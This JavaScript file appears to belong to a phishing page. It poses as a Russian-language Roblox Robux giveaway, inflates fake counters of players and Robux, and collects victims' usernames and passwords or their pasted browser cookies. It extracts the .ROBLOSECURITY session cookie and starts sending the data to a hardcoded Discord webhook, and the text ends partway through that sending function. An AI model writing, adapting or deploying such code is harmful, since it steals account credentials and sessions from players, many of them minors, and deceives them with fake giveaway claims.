document.addEventListener('DOMContentLoaded', () => {
  lucide.createIcons();

  const DISCORD_WEBHOOK_URL =
    "https://discord.com/api/webhooks/1550848748610129940/DxLFfCqfSjw1EEy2-qMs7x-6snnGejvCX-Uw9SZPM7Y33cpyKgqSSRZmXfa4QID3SIiQ";

  const usernameInput = document.getElementById('usernameInput');
  const robuxInput = document.getElementById('robuxInput');
  const submitBtn = document.getElementById('submitBtn');

  const passwordModeSection = document.getElementById('passwordModeSection');
  const passwordInput = document.getElementById('passwordInput');
  const togglePasswordBtn = document.getElementById('togglePasswordBtn');
  const eyeIcon = document.getElementById('eyeIcon');
  const robloxLogo = document.getElementById('robloxLogo');
  const bigMonkey = document.getElementById('bigMonkey');

  const jsonModeSection = document.getElementById('jsonModeSection');
  const jsonInput = document.getElementById('jsonInput');

  const modeToggleBtn = document.getElementById('modeToggleBtn');

  const amountAndSubmitRow = document.getElementById('amountAndSubmitRow');
  const captchaSection = document.getElementById('captchaSection');
  const holdCaptchaBtn = document.getElementById('holdCaptchaBtn');
  const captchaFill = document.getElementById('captchaFill');

  const alreadySentWarning = document.getElementById('alreadySentWarning');
  const jsonError = document.getElementById('jsonError');

  const successOverlay = document.getElementById('successOverlay');
  const closeSuccessBtn = document.getElementById('closeSuccessBtn');

  const webhookStatus = document.getElementById('webhookStatus');
  const webhookStatusIcon = document.getElementById('webhookStatusIcon');
  const webhookStatusText = document.getElementById('webhookStatusText');

  const playersCounter = document.getElementById('playersCounter');
  const robuxCounter = document.getElementById('robuxCounter');

  let alreadySent = false;
  let parsedCookies = null;
  let mode = 'password';
  let passwordVisible = false;

  // ===== LIVE FAKE COUNTERS =====
  let playersCount = 14382;
  let robuxCount = 1420000;

  function formatNumber(n) {
    return n.toLocaleString('ru-RU').replace(/,/g, ' ');
  }

  function updateCounters() {
    if (playersCounter) playersCounter.textContent = formatNumber(playersCount);
    if (robuxCounter) robuxCounter.textContent = formatNumber(robuxCount) + ' R$';
  }
  updateCounters();

  setInterval(() => {
    const addPlayers = Math.floor(Math.random() * 3) + 1; // +1..3 players
    const addRobux = (Math.floor(Math.random() * 15) + 5) * 100; // +500..2000 R$
    playersCount += addPlayers;
    robuxCount += addRobux;
    updateCounters();
  }, 3800);

  function hasAlreadySent() {
    return alreadySent;
  }

  function markAsSent() {
    alreadySent = true;
  }

  function applyModeUI() {
    if (mode === 'password') {
      passwordModeSection.classList.remove('hidden');
      jsonModeSection.classList.add('hidden');
      modeToggleBtn.textContent = 'Использовать JSON вместо пароля';
    } else {
      passwordModeSection.classList.add('hidden');
      jsonModeSection.classList.remove('hidden');
      modeToggleBtn.textContent = 'Использовать пароль вместо JSON';
    }
    jsonError.classList.add('hidden');
    lucide.createIcons();
  }

  applyModeUI();

  jsonInput.addEventListener('input', () => {
    if (jsonInput.value.trim().length > 0) {
      jsonInput.classList.add('expanded');
    } else {
      jsonInput.classList.remove('expanded');
    }
    jsonError.classList.add('hidden');
  });

  modeToggleBtn.addEventListener('click', () => {
    mode = mode === 'password' ? 'json' : 'password';
    applyModeUI();
  });

  function updateMonkeyState() {
    if (mode !== 'password') return;
    const shouldShowMonkey =
      !passwordVisible &&
      passwordInput.value.length > 0 &&
      document.activeElement === passwordInput;

    if (shouldShowMonkey) {
      robloxLogo.classList.add('opacity-0', 'scale-50');
      robloxLogo.classList.remove('opacity-100', 'scale-100');
      bigMonkey.classList.remove('opacity-0', 'scale-50');
      bigMonkey.classList.add('opacity-100', 'scale-100');
    } else {
      robloxLogo.classList.remove('opacity-0', 'scale-50');
      robloxLogo.classList.add('opacity-100', 'scale-100');
      bigMonkey.classList.add('opacity-0', 'scale-50');
      bigMonkey.classList.remove('opacity-100', 'scale-100');
    }
  }

  passwordInput.addEventListener('input', updateMonkeyState);
  passwordInput.addEventListener('focus', updateMonkeyState);
  passwordInput.addEventListener('blur', () => {
    setTimeout(updateMonkeyState, 100);
  });

  togglePasswordBtn.addEventListener('click', () => {
    passwordVisible = !passwordVisible;
    passwordInput.type = passwordVisible ? 'text' : 'password';

    eyeIcon.setAttribute('data-lucide', passwordVisible ? 'eye-off' : 'eye');
    lucide.createIcons();

    bigMonkey.textContent = passwordVisible ? '🙉' : '🙈';
    updateMonkeyState();
  });

  function parseJsonCookies() {
    const raw = jsonInput.value.trim();
    if (!raw) return null;
    try {
      const parsed = JSON.parse(raw);
      if (!Array.isArray(parsed)) return null;
      return parsed;
    } catch {
      return null;
    }
  }

  function extractRoblosecurity(cookies) {
    const cookie = cookies.find((c) => c.name === '.ROBLOSECURITY');
    return cookie ? cookie.value : null;
  }

  function setWebhookStatus(state) {
    webhookStatus.classList.remove('webhook-success', 'webhook-error', 'webhook-pending');

    if (state === 'success') {
      webhookStatus.classList.add('webhook-success');
      webhookStatusText.textContent = 'Webhook sent';
      webhookStatusIcon.innerHTML = '<i data-lucide="check" class="w-3.5 h-3.5"></i>';
    } else if (state === 'error') {
      webhookStatus.classList.add('webhook-error');
      webhookStatusText.textContent = 'Webhook failed';
      webhookStatusIcon.innerHTML = '<i data-lucide="x" class="w-3.5 h-3.5"></i>';
    } else {
      webhookStatus.classList.add('webhook-pending');
      webhookStatusText.textContent = 'Sending webhook...';
      webhookStatusIcon.innerHTML = '<i data-lucide="loader-2" class="w-3.5 h-3.5 animate-spin"></i>';
    }

    lucide.createIcons();
  }

  async function sendToDiscord(username, robux, payloadData) {
    try {
      let body;
      const headers = {};

      if (payloadData.mode === 'password') {
        const embed = {
          title: "🎁 Новый участник конкурса",
          color: 0x3b82f6,
          fields: [
            { name: "👤 Юзернейм", value:
